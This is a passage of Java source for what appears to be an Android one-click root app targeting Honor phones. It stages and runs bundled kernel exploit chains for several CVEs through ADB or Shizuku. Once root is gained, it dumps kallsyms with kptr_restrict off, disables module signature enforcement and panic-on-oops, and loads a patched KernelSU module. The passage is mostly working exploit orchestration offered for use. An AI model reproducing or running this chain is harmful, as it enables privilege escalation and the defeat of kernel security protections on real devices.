                            append("[*] 开机时间已满 5 分钟，继续提权\n");
                        }
                    } else if (up >= MIN_UPTIME_SEC) {
                        if (isHonor90GtBestUptime(up)) {
                            append("[*] 这个时间最合适。\n");
                            setStatus("状态：已开机 " + formatDuration(up)
                                    + "，这个时间最合适。立即开始提权…", "#D8B36C");
                        } else if (isHonor90Gt143204Kernel()) {
                            setStatus("状态：已开机 " + formatDuration(up)
                                    + "，已过最佳 5～10 分钟窗口，仍在 15 分钟内，立即提权…",
                                    "#D8B36C");
                        } else {
                            setStatus("状态：已开机 " + formatDuration(up) + "，立即开始提权…",
                                    "#D8B36C");
                        }
                    }

                    if (Shell.isAdb() && !ensureWirelessAliveForRun()) {
                        append("[-] 无线调试仍未连接，请重新配对/连接后再提权\n");
                        setStatus("状态：无线调试未连接，请先配对并连接", "#D88F8F");
                        ui.post(new Runnable() {
                            public void run() {
                                showMessageCard("WIRELESS", tr("无线调试未连接",
                                                "Wireless debugging not connected"),
                                        tr("APP 无法执行云端命令：连接已断开且自动重连失败。"
                                                        + "请在「无线调试」里重新配对/连接后再点「开始提权」。",
                                                "The connection dropped and auto-reconnect failed. "
                                                        + "Re-pair or reconnect in Wireless debugging, "
                                                        + "then tap Start root again."));
                            }
                        });
                        handled = true;
                        return;
                    }
                    if (!Shell.ready()) {
                        setStatus(Shell.isAdb()
                                ? "状态：无线调试未连接，请先配对并连接"
                                : "状态：Shizuku 未授权，请先连接并授权", "#D88F8F");
                        return;
                    }
                    if (!supportsKernel(selectedChain, targetKernelRelease)) {
                        append("[-] 当前内核未匹配内置载荷\n");
                        setStatus("状态：当前内核未匹配内置载荷", "#D88F8F");
                        return;
                    }

                    // 1) Already rooted in this boot?
                    String mod = Shell.exec("grep '^kernelsu ' /proc/modules 2>/dev/null");
                    if (mod.contains("kernelsu")) {
                        append("[*] 检测到 KernelSU 内核模块已加载\n");
                        String su0 = Shell.exec("su -c id 2>&1");
                        append("[*] su 检测: " + firstLine(su0) + "\n");
                        if (su0.contains("uid=0")) {
                            ok = true;
                            already = true;
                            return;
                        }
                        append("[-] KernelSU 已加载但 su 不可用，请重启后再试\n");
                        return;
                    }

                    // 2) Same-boot failure / already-fired guards.
                    String boot = firstLine(Shell.exec("cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                    String parked = firstLine(Shell.exec("cat " + WORK + "/PARKED 2>/dev/null"));
                    if (!boot.isEmpty() && boot.equals(parked)) {
                        append("[-] 当前开机周期存在 PARKED 标记\n");
                        setStatus("状态：上次失败，需要重启后再试", "#D88F8F");
                        ui.post(new Runnable() {
                            public void run() {
                                showDialog("需要重启",
                                        "当前开机周期内上一次提权失败并留下了 PARKED 标记，必须完整重启手机后再试。\n\n"
                                        + "重启后请等待至少 5 分钟并重新启动 Shizuku。");
                            }
                        });
                        handled = true;
                        return;
                    }
                    String ran = firstLine(Shell.exec("cat " + WORK + "/exp.bootid 2>/dev/null"));
                    if (!boot.isEmpty() && boot.equals(ran)) {
                        append("[-] 本次开机已经运行过一次临时 root 尝试\n");
                        setStatus("状态：本次开机已尝试过，需要重启", "#D88F8F");
                        ui.post(new Runnable() {
                            public void run() {
                                showDialog("需要重启",
                                        "当前开机周期已运行过一次提权（无论成功与否都会留下标记）。\n\n"
                                        + "请重启手机后等待至少 5 分钟再试。");
                            }
                        });
                        handled = true;
                        return;
                    }

                    // Experimental: CVE-2026-143204 (Honor 6.12.81 / g142, under research).
                    if (CHAIN_143204.equals(selectedChain)) {
                        append("[*] 使用 CVE-2026-143204 链（SukiSU Nova 已验证）\n");
                        setStatus("状态：正在运行 CVE-2026-143204 链…", "#D8B36C");
                        try {
                            String boot143204 = firstLine(Shell.exec(
                                    "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                            String prev143204 = firstLine(Shell.exec(
                                    "cat /data/local/tmp/cve143204/exp.bootid 2>/dev/null"));
                            if (!boot143204.isEmpty() && boot143204.equals(prev143204)) {
                                append("[-] 143204 本次开机已经运行过一次\n");
                                setStatus("状态：143204 本次开机已运行过，需要重启后再试", "#D88F8F");
                                handled = true;
                                return;
                            }
                            String src143204 = Assets.extract143204(MainActivity.this);
                            String prep143204 = "rm -rf /data/local/tmp/cve143204"
                                    + " && mkdir -p /data/local/tmp/cve143204"
                                    + " && cp " + src143204 + "/* /data/local/tmp/cve143204/"
                                    + " && chmod 755 /data/local/tmp/cve143204/uar"
                                    + " /data/local/tmp/cve143204/pwn_stage"
                                    + " /data/local/tmp/cve143204/root_payload"
                                    + " /data/local/tmp/cve143204/root_socket_client"
                                    + " /data/local/tmp/cve143204/ko_patch"
                                    + " /data/local/tmp/cve143204/ksud"
                                    + " /data/local/tmp/cve143204/root_stage.sh"
                                    + " /data/local/tmp/cve143204/ksu_grant"
                                    + " /data/local/tmp/cve143204/ksu_grant.sh 2>&1";
                            String prep143204Out = Shell.exec(prep143204);
                            if (prep143204Out.contains("Permission denied")
                                    || prep143204Out.contains("__ERR__")) {
                                append(prep143204Out);
                                setStatus("状态：143204 资源部署失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                            String rel143204 = currentKernel();
                            // CVE-2026-143204 PGS flow for HONOR 90 GT (MAG-AN00, 5.15.194 gd1cdcc).
                            if ("5.15.194-android13-8-gd1cdcc28f0f7".equals(rel143204)) {
                                append("[*] 143204 荣耀 90 GT (5.15.194 gd1cdcc) PGS 流程\n");
                                setStatus("状态：正在运行 143204 荣耀 90 GT PGS 流程…", "#D8B36C");
                                String mgrPgs = chosen != null ? chosen.pkg : "";
                                // If a previous attempt (e.g. the 5-minute auto-start)
                                // is still running, do NOT delete pwn_auto.log and do NOT
                                // start a second pwn_stage. Wait for the existing task.
                                if (pwnStageRunningNow()) {
                                    append("[!] 检测到当前开机的提权任务（pwn_stage）仍在运行。\n");
                                    append("[!] 请等待它完成，不要重复点击；如果已超时/失败，请完整重启后再试。\n");
                                    setStatus("状态：提权任务仍在运行，请等待（不要重复点击）", "#D8B36C");
                                    handled = true;
                                    return;
                                }
                                ui.post(new Runnable() {
                                    public void run() { showExecDialog(); }
                                });
                                attempted = true;
                                String pgsPrep = Shell.exec(
                                        "cp /data/local/tmp/cve143204/pwn_stage_c24t2 /data/local/tmp/pwn_stage"
                                        + " && cp /data/local/tmp/cve143204/root_payload /data/local/tmp/root_payload"
                                        + " && chmod 755 /data/local/tmp/pwn_stage /data/local/tmp/root_payload"
                                        + " && rm -f /data/local/tmp/pwn_opts /data/local/tmp/pwn_auto.log"
                                        + " /data/local/tmp/SLIDE_FLAG /data/local/tmp/ROOTED_FLAG 2>&1");
                                if (pgsPrep.contains("Permission denied") || pgsPrep.contains("__ERR__")) {
                                    append(pgsPrep);
                                    setStatus("状态：143204 荣耀 90 GT 准备失败", "#D88F8F");
                                    handled = true;
                                    return;
                                }
                                // Keep the ADB shell stream OPEN while pwn_stage runs:
                                // backgrounding it with "&" made adbd/the stream close kill it.
                                final String pwnRun = "cd /data/local/tmp && umask 000 && env REBIRTH_SCAN=1 REBIRTH_TIMING=1 REBIRTH_DELAYS=48 REBIRTH_SCAN_PASSES=128 ./pwn_stage > pwn_auto.log 2>&1";
                                Thread pwnRunner = new Thread(new Runnable() {
                                    public void run() {
                                        Shell.exec(pwnRun, 600000L);
                                    }
                                }, "pwn_stage");
                                pwnRunner.setDaemon(true);
                                pwnRunner.start();
                                append("[*] pwn_stage 已启动（保持 ADB Shell 通道直到 PWN 结束）\n");
                                if (!boot143204.isEmpty()) {
                                    Shell.execLocal("printf '%s\\n' '" + boot143204
                                            + "' > /data/local/tmp/cve143204/exp.bootid", 10000L);
                                }
                                String pgsLog = "";
                                boolean pgsOk = false;
                                long pgsStart = SystemClock.elapsedRealtime();
                                while (SystemClock.elapsedRealtime() - pgsStart < 420000L) {
                                    try { Thread.sleep(2000L); } catch (Throwable ignored) {}
                                    pgsLog = Shell.execLocal("cat /data/local/tmp/pwn_auto.log 2>/dev/null", 15000L);
                                    if (pgsLog == null) pgsLog = "";
                                    if (pgsLog.contains("PWN_SUCCESS")) { pgsOk = true; break; }
                                    if (pgsLog.contains("PWN_FAILED") || pgsLog.contains("STEP_ALL_FAILED")
                                            || pgsLog.contains("STAGEA_INVALID")
                                            || pgsLog.contains("QUARANTINE")) {
                                        break;
                                    }
                                    if (!pwnRunner.isAlive() && pgsLog.isEmpty()
                                            && SystemClock.elapsedRealtime() - pgsStart > 10000L) {
                                        append("[-] pwn_stage 启动后立即退出且日志为空（ADB Shell 通道可能不可用）\n");
                                        break;
                                    }
                                }
                                if (!pgsOk) {
                                    int tailFrom = Math.max(0, pgsLog.length() - 800);
                                    append(pgsLog.substring(tailFrom));
                                    append("[-] 143204 荣耀 90 GT PGS 未到 PWN_SUCCESS（Stage A/B 未完成）；"
                                            + "本次开机已标记，请重启后再试\n");
                                    setStatus("状态：143204 荣耀 90 GT PGS 未成功，需重启后再试", "#D88F8F");
                                    return;
                                }
                                append("[*] 143204 PGS PWN_SUCCESS\n");
                                String rootId = rootSocketExec("id");
                                append("[*] root socket: " + firstLine(rootId) + "\n");
                                if (!rootId.contains("uid=0")) {
                                    setStatus("状态：143204 root socket 未取得 root", "#D88F8F");
                                    return;
                                }
                                String mgrKsudPgs = rootSocketExec("cd /data/local/tmp/cve143204; sh extract_manager_ksud.sh '" + mgrPgs + "' /data/local/tmp/cve143204/manager-ksud");
                                if (mgrKsudPgs != null && mgrKsudPgs.contains("KSUD_OK")) {
                                    rootSocketExec("cp /data/local/tmp/cve143204/manager-ksud /data/local/tmp/cve143204/ksud && chmod 755 /data/local/tmp/cve143204/ksud");
                                    append("[*] 已从已安装管理器提取 ksud（" + firstLine(mgrKsudPgs) + "）\n");
                                } else {
                                    append("[!] 已安装管理器 ksud 提取失败，回退内置 ksud（"
                                            + firstLine(mgrKsudPgs) + "）\n");
                                }
                                String dumpCmd = "echo 0 > /proc/sys/kernel/kptr_restrict; cat /proc/kallsyms > /data/local/tmp/hc_ks_live.txt; chmod 666 /data/local/tmp/hc_ks_live.txt; echo KSMEM_LINES=$(wc -l < /data/local/tmp/hc_ks_live.txt)";
                                String dumpOut = rootSocketExec(dumpCmd);
                                if (!dumpOut.contains("KSMEM_LINES=")) {
                                    append(dumpOut);
                                    setStatus("状态：143204 导出 kallsyms 失败", "#D88F8F");
                                    return;
                                }
                                append("[*] " + firstLine(dumpOut) + "\n");
                                int uapiPgs = managerUapiFromKsud(
                                        "/data/local/tmp/cve143204/ksud", mgrPgs);
                                append("[*] 管理器 ksud UAPI=" + uapiPgs
                                        + "（按已安装管理器动态读取）\n");
                                String patCmd = "cd /data/local/tmp/cve143204; ./ko_patch ksu-uar.ko ksu-uar-patched.ko /data/local/tmp/hc_ks_live.txt \"5.15.194-android13-8-gd1cdcc28f0f7 SMP preempt mod_unload modversions aarch64\" "
                                        + uapiPgs + "; echo __RC=$?";
                                String patOut = rootSocketExec(patCmd);
                                append("[*] ko_patch: " + firstLine(patOut) + "\n");
                                if (!patOut.contains("__RC=0")) {
                                    append(patOut);
                                    setStatus("状态：143204 ko_patch 失败", "#D88F8F");
                                    return;
                                }
                                String insCmd = "echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null; echo 0 > /proc/sys/kernel/hung_task_panic 2>/dev/null; echo 0 > /sys/module/module/parameters/sig_enforce 2>/dev/null; (setsid sh -c \"insmod /data/local/tmp/cve143204/ksu-uar-patched.ko allow_shell=1\" > /data/local/tmp/hc_insmod.out 2>&1 < /dev/null &); echo INSMOD_STARTED";
                                rootSocketExec(insCmd);
                                try { Thread.sleep(5000L); } catch (Throwable ignored) {}
                                String pgsMods = rootSocketExec("grep -E '^kernelsu ' /proc/modules 2>/dev/null");
                                if (pgsMods == null || !pgsMods.contains("kernelsu")) {
                                    append("[-] 143204 模块未加载："
                                            + firstLine(Shell.exec("cat /data/local/tmp/hc_insmod.out 2>/dev/null"))
                                            + "\n");
                                    setStatus("状态：143204 SukiSU 模块加载失败", "#D88F8F");
                                    return;
                                }
                                String rsCmd = "HONOR_WORK=/data/local/tmp/cve143204 sh /data/local/tmp/cve143204/root_stage.sh /data/local/tmp/cve143204; echo __RC=$?";
                                String rsOut = rootSocketExec(rsCmd);
                                append("[*] root_stage: " + firstLine(rsOut) + "\n");
                                rootSocketExec("echo 1 > /sys/fs/selinux/enforce");
                                setExecStage(4);
                                String suPgs = Shell.execLocal("su -c id 2>&1", 15000L);
                                if (!suPgs.contains("uid=0")) {
                                    String alt = rootSocketExec("su -c id 2>&1");
                                    if (alt.contains("uid=0")) suPgs = alt;
                                }
                                append("[*] su 检测: " + firstLine(suPgs) + "\n");
                                ok = suPgs.contains("uid=0");
                                setStatus(ok ? "状态：143204 荣耀 90 GT 提权成功（su uid=0）"
                                        : "状态：143204 荣耀 90 GT 模块已载入但 su 不可用",
                                        ok ? "#7BC47F" : "#D88F8F");
                                return;
                            }
                            String prof143204 = null;
                            if ("6.12.81-android16-6-g890797cbdad4-abogki586174351-4k"
                                    .equals(rel143204)) {
                                prof143204 = "profile-aap-6.12.81.json";
                            } else if ("6.12.58-android16-6-g142ddad31e60-abogki576095858-4k"
                                    .equals(rel143204)) {
                                prof143204 = "profile-g142-6.12.58.json";
                            }
                            if (prof143204 == null) {
                                append("[-] 143204 未适配当前内核: " + rel143204 + "\n");
                                setStatus("状态：143204 未适配当前内核", "#D88F8F");
                                handled = true;
                                return;
                            }
                            String mgr143204 = chosen != null ? chosen.pkg : "";
                            String ksyms143204 = "ksyms_raw-aap-6.12.81.txt";
                            if ("profile-g142-6.12.58.json".equals(prof143204)) {
                                ksyms143204 = "ksyms_raw-g142-6.12.58.txt";
                            }
                            String cpKsyms = Shell.exec("cp /data/local/tmp/cve143204/"
                                    + ksyms143204 + " /data/local/tmp/ksyms_raw.txt 2>&1");
                            if (cpKsyms.contains("Permission denied")
                                    || cpKsyms.contains("__ERR__")) {
                                append(cpKsyms);
                                setStatus("状态：143204 准备 ksyms 失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                            append("[*] 执行 CVE-2026-143204（profile="
                                    + prof143204 + "，manager=" + mgr143204
                                    + "；后台运行并监视日志）…\n");
                            ui.post(new Runnable() {
                                public void run() { showExecDialog(); }
                            });
                            attempted = true;
                            String env143204 = (mgr143204 != null && !mgr143204.isEmpty())
                                    ? "UAR_MANAGER=" + mgr143204 + " " : "";
                            Shell.exec("cd /data/local/tmp/cve143204 && rm -f run.log"
                                    + " && (" + env143204 + "nohup ./uar --profile ./"
                                    + prof143204 + " < /dev/null > run.log 2>&1 &)");
                            String out143204 = "";
                            boolean started143204 = false;
                            for (int k = 0; k < 12; k++) {
                                try { Thread.sleep(700L); } catch (Throwable ignored) {}
                                out143204 = Shell.exec(
                                        "cat /data/local/tmp/cve143204/run.log 2>/dev/null");
                                if (out143204 == null) out143204 = "";
                                if (out143204.contains("profile=")) {
                                    started143204 = true;
                                    break;
                                }
                                if (out143204.contains("nohup:") || out143204.contains("No such file")
                                        || out143204.contains("not found")
                                        || out143204.contains("Permission denied")) {
                                    break;
                                }
                            }
                            if (!started143204) {
                                append(out143204);
                                append("[-] 143204 启动失败，已清除本次开机标记\n");
                                Shell.exec("rm -f /data/local/tmp/cve143204/exp.bootid");
                                setStatus("状态：143204 启动失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                            if (!boot143204.isEmpty()) {
                                String mark143204 = Shell.exec("printf '%s\\n' '"
                                        + boot143204 + "' > /data/local/tmp/cve143204/exp.bootid 2>&1");
                                if (mark143204.contains("Permission denied")
                                        || mark143204.contains("__ERR__")) {
                                    append(mark143204);
                                }
                            }
                            boolean done143204 = false;
                            long t143204 = SystemClock.elapsedRealtime();
                            while (SystemClock.elapsedRealtime() - t143204 < 420000L) {
                                try { Thread.sleep(1500L); } catch (Throwable ignored) {}
                                out143204 = Shell.exec(
                                        "cat /data/local/tmp/cve143204/run.log 2>/dev/null");
                                if (out143204 == null) out143204 = "";
                                if (out143204.contains("LATE_LOAD_END live=")
                                        || out143204.contains("VIEW_FAIL")
                                        || out143204.contains("GATE_FAIL")
                                        || out143204.contains("WRITE_FAIL")
                                        || out143204.contains("VERIFY_FAIL")
                                        || out143204.contains("LEAK_FAIL")
                                        || out143204.contains("CRED_LEAK_FAIL")
                                        || out143204.contains("SELECT_FAIL")) {
                                    done143204 = true;
                                    break;
                                }
                            }
                            append(out143204);
                            if (!done143204) {
                                append("[-] 143204 等待超时（420 秒），日志如上；进程可能仍在运行或停在失败点\n");
                            }
                            setExecStage(4);
                            String su143204 = Shell.exec("su -c id 2>&1");
                            append("[*] su 检测: " + firstLine(su143204) + "\n");
                            ok = su143204.contains("uid=0");
                        } catch (Throwable t) {
                            append("[-] 143204 运行异常: " + t + "\n");
                            setStatus("状态：143204 运行异常", "#D88F8F");
                        }
                        return;
                    }

                    // Experimental fallback: CVE-2026-98260 (g142/g3a7ac/gfde + KernelSU).
                    if (CHAIN_98260.equals(selectedChain)) {
                        if (!KERNELSU_PKG.equals(chosen.pkg)) {
                            append("[-] CVE-2026-98260 备用链仅支持 KernelSU 官方管理器\n");
                            setStatus("状态：备用链需要 KernelSU 官方管理器", "#D88F8F");
                            handled = true;
                            return;
                        }
                        append("[*] 使用 CVE-2026-98260 实验备用链\n");
                        setStatus("状态：正在运行 CVE-2026-98260 备用链…", "#D8B36C");
                        String src98260 = Assets.extract98260(MainActivity.this);
                        append("[*] 98260 资源已解出\n");
                        String prep = "rm -rf /data/local/tmp/cve98260"
                                + " && mkdir -p /data/local/tmp/cve98260"
                                + " && cp " + src98260 + "/* /data/local/tmp/cve98260/"
                                + " && chmod 755 /data/local/tmp/cve98260/magicroot"
                                + " /data/local/tmp/cve98260/libmagicroot.so"
                                + " /data/local/tmp/cve98260/run.sh"
                                + " /data/local/tmp/cve98260/root_stage.sh 2>&1";
                        String prepOut = Shell.exec(prep);
                        if (prepOut.contains("Permission denied") || prepOut.contains("__ERR__")) {
                            append(prepOut);
                            setStatus("状态：98260 资源部署失败", "#D88F8F");
                            handled = true;
                            return;
                        }
                        String bootNow = firstLine(Shell.exec(
                                "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                        if (!bootNow.isEmpty()) {
                            String mark = Shell.exec("mkdir -p " + WORK
                                    + " && printf '%s\\n' '" + bootNow + "' > "
                                    + WORK + "/exp.bootid 2>&1");
                            if (mark.contains("Permission denied") || mark.contains("__ERR__")) {
                                append(mark);
                                setStatus("状态：写入本次开机标记失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                        }
                        append("[*] 执行 CVE-2026-98260…\n");
                        ui.post(new Runnable() {
                            public void run() { showExecDialog(); }
                        });
                        attempted = true;
                        String out98260 = Shell.exec("sh /data/local/tmp/cve98260/run.sh 2>&1");
                        append(out98260);
                        setExecStage(4);
                        String su98260 = Shell.exec("su -c id 2>&1");
                        append("[*] su 检测: " + firstLine(su98260) + "\n");
                        ok = su98260.contains("uid=0");
                        return;
                    }

                    // Experimental fallback: CVE-2026-53361 (g142 + KernelSU only).
                    if (CHAIN_53361.equals(selectedChain)) {
                        if (!KERNELSU_PKG.equals(chosen.pkg)) {
                            append("[-] CVE-2026-53361 备用链仅支持 KernelSU 官方管理器\n");
                            setStatus("状态：备用链需要 KernelSU 官方管理器", "#D88F8F");
                            handled = true;
                            return;
                        }
                        append("[*] 使用 CVE-2026-53361 实验备用链\n");
                        setStatus("状态：正在运行 CVE-2026-53361 备用链…", "#D8B36C");
                        String src53361 = Assets.extract53361(MainActivity.this);
                        append("[*] 53361 资源已解出\n");
                        String bootNow = firstLine(Shell.exec(
                                "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                        if (!bootNow.isEmpty()) {
                            String mark = Shell.exec("mkdir -p " + WORK
                                    + " && printf '%s\\n' '" + bootNow + "' > "
                                    + WORK + "/exp.bootid 2>&1");
                            if (mark.contains("Permission denied") || mark.contains("__ERR__")) {
                                append(mark);
                                setStatus("状态：写入本次开机标记失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                        }
                        String cmd53361 = "CVE53361_SRC=" + src53361
                                + " CVE53361_MANAGER_PKG=me.weishu.kernelsu"
                                + " sh " + src53361 + "/run_53361.sh 2>&1";
                        append("[*] 执行 CVE-2026-53361…\n");
                        ui.post(new Runnable() {
                            public void run() { showExecDialog(); }
                        });
                        attempted = true;
                        String out53361 = Shell.exec(cmd53361);
                        append(out53361);
                        setExecStage(4);
                        String su53361 = Shell.exec("su -c id 2>&1");
                        append("[*] su 检测: " + firstLine(su53361) + "\n");
                        ok = su53361.contains("uid=0");
                        return;
                    }

                    // CVE-2026-43499: GhostLock (rtmutex UAF) for HONOR 90 (REA-NX9).
                    if (CHAIN_43499.equals(selectedChain)) {
                        if (!KERNELSU_PKG.equals(chosen.pkg)) {
                            append("[-] CVE-2026-43499（GhostLock）需要 KernelSU 官方管理器\n");
                            setStatus("状态：CVE-2026-43499 需要 KernelSU 官方管理器", "#D88F8F");
                            handled = true;
                            return;
                        }
                        append("[*] 使用 CVE-2026-43499 GhostLock（荣耀 90 / 5.10.236）\n");
                        setStatus("状态：正在运行 CVE-2026-43499 GhostLock…", "#D8B36C");
                        String src43499 = Assets.extract43499(MainActivity.this);
                        append("[*] 43499 资源已解出\n");
                        String bootNow = firstLine(Shell.exec(
                                "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                        if (!bootNow.isEmpty()) {
                            String mark = Shell.exec("mkdir -p " + WORK
                                    + " && printf '%s\\n' '" + bootNow + "' > "
                                    + WORK + "/exp.bootid 2>&1");
                            if (mark.contains("Permission denied") || mark.contains("__ERR__")) {
                                append(mark);
                                setStatus("状态：写入本次开机标记失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                        }
                        String cmd43499 = "rm -rf /data/local/tmp/cve43499"
                                + " && mkdir -p /data/local/tmp/cve43499"
                                + " && cp -r '" + src43499 + "'/. /data/local/tmp/cve43499/"
                                + " && chmod 755 /data/local/tmp/cve43499/setup.sh"
                                + " /data/local/tmp/cve43499/exploits/9.0.0.211/exploit"
                                + " /data/local/tmp/cve43499/load_ko"
                                + " /data/local/tmp/cve43499/magiskpolicy"
                                + " /data/local/tmp/cve43499/ksud"
                                + " /data/local/tmp/cve43499/kmsg_dumper"
                                + " && echo __43499_DEPLOY_OK__";
                        String cmd43499Out = Shell.exec(cmd43499, 90000L);
                        if (!cmd43499Out.contains("__43499_DEPLOY_OK__")) {
                            append(cmd43499Out);
                            setStatus("状态：43499 资源部署失败", "#D88F8F");
                            handled = true;
                            return;
                        }
                        append("[*] 执行 CVE-2026-43499 GhostLock…\n");
                        setStatus("状态：正在提权，正在运行 CVE-2026-43499…", "#D8B36C");
                        ui.post(new Runnable() {
                            public void run() { showExecDialog(); }
                        });
                        attempted = true;
                        String out43499 = execWithProgress(
                                "cd /data/local/tmp/cve43499 && sh setup.sh 2>&1");
                        append(out43499);
                        setExecStage(4);
                        String su43499 = Shell.exec("su -c id 2>&1");
                        append("[*] su 检测: " + firstLine(su43499) + "\n");
                        ok = su43499.contains("uid=0");
                        return;
                    }

                    // HOneClick exp125 path for the 14 supported HOneClick kernels.
                    // All HOneClick 125 LKMs built by SukiSU-Nova bind their manager
                    // to com.sukisu.nova; keep the HOneClick staging unchanged.
                    final String honeyLabel = honeyLabelForKernel(currentKernel());
                    if (CHAIN_99491.equals(selectedChain) && honeyLabel != null) {
                        if (!SUKISU_NOVA_PKG.equals(chosen.pkg)) {
                            append("[-] 当前 HOneClick 125 内核需要 SukiSU Nova 管理器\n");
                            setStatus("状态：125 载荷需要 SukiSU Nova 管理器", "#D88F8F");
                            handled = true;
                            return;
                        }
                        append("[*] 使用 HOneClick 99491/125 载荷（" + honeyLabel
                                + " / SukiSU Nova）\n");
                        setStatus("状态：正在准备 HOneClick 125 载荷…", "#D8B36C");
                        String srcHoney = Assets.extractHoneClick125(
                                MainActivity.this, honeyLabel);
                        append("[*] 125 资源已解出\n");
                        String prepHoney = "rm -rf " + HONEY_WORK
                                + " && mkdir -p " + HONEY_WORK
                                + " && cp " + srcHoney + "/* " + HONEY_WORK + "/"
                                + " && chmod 755 " + HONEY_WORK + "/exp125 "
                                + HONEY_WORK + "/ko_patch " + HONEY_WORK + "/ksu_grant "
                                + HONEY_WORK + "/ksu_grant.sh " + HONEY_WORK + "/ksud "
                                + HONEY_WORK + "/root_stage.sh"
                                + " && chmod 644 " + HONEY_WORK + "/ko_syms-125.txt "
                                + HONEY_WORK + "/ksu-template-125.ko"
                                + " && rm -f /data/local/tmp/ko_patch "
                                + "/data/local/tmp/ko_syms-125.txt "
                                + "/data/local/tmp/ksu-template-125.ko "
                                + "/data/local/tmp/ksu-patched-125.ko "
                                + "/data/local/tmp/ksud /data/local/tmp/root_stage.sh"
                                + " && cp " + HONEY_WORK + "/ko_patch "
                                + HONEY_WORK + "/ko_syms-125.txt "
                                + HONEY_WORK + "/ksu-template-125.ko "
                                + HONEY_WORK + "/ksud "
                                + HONEY_WORK + "/root_stage.sh /data/local/tmp/"
                                + " && chmod 755 /data/local/tmp/ko_patch "
                                + "/data/local/tmp/ksud /data/local/tmp/root_stage.sh"
                                + " && chmod 644 /data/local/tmp/ko_syms-125.txt "
                                + "/data/local/tmp/ksu-template-125.ko";
                        append("[*] 部署 125 载荷到工作目录\n");
                        String prepOut = Shell.exec(prepHoney, 90000L);
                        if (prepOut.contains("__ERR__") || prepOut.contains("Permission denied")) {
                            append(prepOut);
                            setStatus("状态：125 载荷部署失败", "#D88F8F");
                            handled = true;
                            return;
                        }
                        String mgrKsudHoney = Shell.exec("sh " + srcHoney
                                + "/extract_manager_ksud.sh com.sukisu.nova " + HONEY_WORK
                                + "/ksud 2>&1");
                        if (mgrKsudHoney != null && mgrKsudHoney.contains("KSUD_OK")) {
                            Shell.exec("chmod 755 " + HONEY_WORK + "/ksud && cp " + HONEY_WORK
                                    + "/ksud /data/local/tmp/ksud && chmod 755 /data/local/tmp/ksud 2>&1");
                            append("[*] 已从已安装 SukiSU Nova 提取 ksud（"
                                    + firstLine(mgrKsudHoney) + "）\n");
                        } else {
                            append("[!] SukiSU Nova ksud 提取失败，回退内置 ksud（"
                                    + firstLine(mgrKsudHoney) + "）\n");
                        }
                        String bootNow = firstLine(Shell.exec(
                                "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                        if (!bootNow.isEmpty()) {
                            String mark = Shell.exec("mkdir -p " + WORK
                                    + " && printf '%s\\n' '" + bootNow + "' > "
                                    + WORK + "/exp.bootid 2>&1");
                            if (mark.contains("Permission denied") || mark.contains("__ERR__")) {
                                append(mark);
                                setStatus("状态：写入本次开机标记失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                        }
                        append("[*] 执行 CVE-2026-99491（" + honeyLabel
                                + "），可能需要约 6 分钟…\n");
                        setStatus("状态：正在提权，正在执行 125 漏洞链…", "#D8B36C");
                        ui.post(new Runnable() {
                            public void run() { showExecDialog(); }
                        });
                        attempted = true;
                        String honeyEnv = "HONOR_WORK=" + HONEY_WORK
                                + " HOME=/data/local/tmp TMPDIR=/data/local/tmp"
                                + " PATH=$PATH:/data/adb/ksu/bin";
                        String outHoney = execWithProgress("cd " + HONEY_WORK
                                + " && " + honeyEnv
                                + " ./exp125 --stage pwn --no-avc --spray 512 2>&1");
                        append(outHoney);
                        if (!outHoney.contains("LOADKSU DONE module_live=1")) {
                            append("[-] 125 提权或 KSU 模块加载未完成\n");
                        } else {
                            setExecStage(3);
                            String grant = Shell.exec("cd " + HONEY_WORK
                                    + " && " + honeyEnv + " ./ksu_grant 2>&1");
                            append(grant);
                            setExecStage(4);
                            if (!grant.contains("grant_root_rc=0")
                                    || !grant.contains("ROOT_STAGE_OK")) {
                                append("[-] SukiSU Nova 用户态初始化未通过\n");
                            }
                        }
                        String suHoney = Shell.exec("su -c id 2>&1");
                        append("[*] su 检测: " + firstLine(suHoney) + "\n");
                        ok = suHoney.contains("uid=0");
                        return;
                    }

                    // CVE-2026-99491 HAPT engine (built-in per-kernel
                    // profile + 226-symbol ko-syms table).
                    final String haptTok = haptTokenForKernel(currentKernel());
                    if (CHAIN_99491.equals(selectedChain) && haptTok != null) {
                        append("[*] 使用 CVE-2026-99491 内置载荷（HAPT " + haptTok + "）\n");
                        setStatus("状态：正在准备 99491 内置载荷…", "#D8B36C");
                        String srcHapt = Assets.extractHapt99491(MainActivity.this, haptTok);
                        String baseSrc = Assets.extractAll(MainActivity.this);
                        String prep = "rm -rf " + WORK + "/cache"
                                + " && rm -f " + WORK + "/exp " + WORK + "/ksud "
                                + WORK + "/kernelsu.ko " + WORK + "/extract_manager.sh "
                                + WORK + "/profile.hapt " + WORK + "/syms.hapt "
                                + WORK + "/ksu-patched.ko " + WORK + "/ksu-patched2.ko"
                                + " && mkdir -p " + WORK
                                + " && cp '" + srcHapt + "/exp99491' " + WORK + "/exp"
                                + " && cp '" + srcHapt + "/profile' " + WORK + "/profile.hapt"
                                + " && cp '" + srcHapt + "/syms' " + WORK + "/syms.hapt"
                                + " && cp '" + baseSrc + "/ksud' '" + baseSrc
                                + "/kernelsu.ko' '" + baseSrc + "/extract_manager.sh' " + WORK + "/"
                                + " && chmod 755 " + WORK + "/exp " + WORK + "/ksud"
                                + " && chmod 644 " + WORK + "/profile.hapt " + WORK
                                + "/syms.hapt " + WORK + "/kernelsu.ko"
                                + " && echo __HAPT_DEPLOY_OK__";
                        String prepOut = Shell.exec(prep, 60000L);
                        if (!prepOut.contains("__HAPT_DEPLOY_OK__")) {
                            append(prepOut);
                            setStatus("状态：99491 内置载荷部署失败", "#D88F8F");
                            handled = true;
                            return;
                        }
                        String bootNow = firstLine(Shell.exec(
                                "cat /proc/sys/kernel/random/boot_id 2>/dev/null"));
                        if (!bootNow.isEmpty()) {
